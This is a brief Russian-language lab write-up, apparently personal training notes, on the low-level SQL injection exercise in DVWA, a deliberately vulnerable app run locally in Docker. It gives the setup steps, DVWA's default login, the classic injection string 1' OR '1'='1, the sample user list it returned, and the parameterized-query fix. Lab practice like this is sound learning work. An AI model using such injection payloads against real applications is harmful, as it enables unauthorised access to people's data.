# DVWA - SQL Injection (Low)

## Цель
Получить данные всех пользователей через уязвимость SQL-инъекции.

## Инструменты
- Kali Linux
- DVWA в Docker
- Firefox

## Шаги

1. Запустил DVWA: `sudo docker-compose up -d`
2. Зашёл на `http://127.0.0.1:4280` (логин `admin`, пароль `password`)
3. Установил уровень безопасности **Low**
4. Перешёл в раздел **SQL Injection**
5. Ввёл в поле User ID: 1' OR '1'='1


## Результат
Приложение вернуло данные всех пользователей:

- admin admin
- Gordon Brown
- Hack Me
- Pablo Picasso
- Bob Smith

## Исправление
Использовать параметризованные запросы (prepared statements).

## Дата
12 июня 2026
